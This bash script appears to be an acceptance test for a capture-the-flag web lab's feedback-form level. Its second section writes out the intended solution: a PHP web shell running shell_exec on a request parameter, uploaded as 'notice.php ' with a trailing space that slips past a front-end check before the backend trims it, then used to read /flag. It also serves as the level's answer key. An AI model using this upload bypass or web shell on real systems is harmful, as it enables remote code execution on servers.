#!/usr/bin/env bash
# 第 09 关验收：正常业务 / 预期解（前置检查与后端的空白语义差）/ 反例 / 无剧透 / 重置
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 18089

echo "== 第 09 关 · Folio CMS 反馈表单 =="
lab_down; lab_up; lab_wait /healthz.php

printf '\n[1] 正常业务\n'
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -F "subject=页面显示异常" -F "contact=ops@example.test" -F "message=列表页在移动端错位" \
  -F "attachment=@$HERE/../09-feedback/src/seed/site-photo.png;filename=site-photo.png" \
  "$BASE/feedback.php" || true)
assert_contains "$redir" "sent=1001" "合法反馈提交成功并生成工单"
page=$(curl -sS "$BASE/index.php")
assert_contains "$page" "site-photo.png" "工单列表出现附件链接"
assert_contains "$page" "页面显示异常" "工单主题保留业务内容"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/uploads/site-photo.png")" "200" "附件可直接打开"

printf '\n[2] 预期解（前置检查保留尾随空格，后端 trim）\n'
cat > "$TMP/notice.php" <<'PHP'
<?php echo "RCE:" . shell_exec($_REQUEST['c'] ?? 'id'); ?>
PHP
# curl 会修剪 filename 参数的尾随空格，这里直接构造 multipart 字节。
raw_post() {
  local name="$1" out="$2" b='----lab09'
  {
    printf -- "--%s\r\nContent-Disposition: form-data; name=\"subject\"\r\n\r\n%s\r\n" "$b" '附件上传'
    printf -- "--%s\r\nContent-Disposition: form-data; name=\"contact\"\r\n\r\nx\r\n" "$b"
    printf -- "--%s\r\nContent-Disposition: form-data; name=\"message\"\r\n\r\ny\r\n" "$b"
    printf -- "--%s\r\nContent-Disposition: form-data; name=\"attachment\"; filename=\"%s\"\r\nContent-Type: application/octet-stream\r\n\r\n" "$b" "$name"
    cat "$TMP/notice.php"
    printf "\r\n--%s--\r\n" "$b"
  } > "$TMP/req.bin"
  curl -sS -o "$out" -w '%{http_code}' -H "Content-Type: multipart/form-data; boundary=$b" \
    --data-binary "@$TMP/req.bin" "$BASE/feedback.php" || true
}
code=$(raw_post 'notice.php ' "$TMP/waf-body")
assert_eq "$code" "302" "带尾随空格的文件名通过前置检查"
out=$(curl -sS "$BASE/uploads/notice.php?c=cat%20/flag" || true)
assert_contains "$out" "$FLAG" "后端修剪文件名后保存为脚本并执行读 flag"
assert_contains "$(curl -sS "$BASE/index.php")" "notice.php" "工单记录引用了修剪后的文件名"

printf '\n[3] 反例\n'
code=$(raw_post 'blocked.php' "$TMP/blocked-body")
assert_eq "$code" "403" "无空格的脚本名被前置检查拦截"
assert_contains "$(cat "$TMP/blocked-body")" "不符合站点规范" "拦截提示是业务文案"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/uploads/blocked.php")" "404" "被拦截的文件没有到达后端"
assert_not_contains "$(curl -sS "$BASE/index.php")" "blocked.php" "工单列表没有出现被拦截的文件"

printf '\n[4] 无剧透\n'
lab_spoiler / /index.php /_folio/assets/admin.js

printf '\n[5] 重置\n'
lab_reset; lab_wait /healthz.php
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -F "subject=重置后反馈" -F "contact=x" -F "message=y" \
  -F "attachment=@$HERE/../09-feedback/src/seed/site-photo.png;filename=again.png" \
  "$BASE/feedback.php" || true)
assert_contains "$redir" "sent=1001" "重置后正常反馈流程仍然成立"

lab_finish
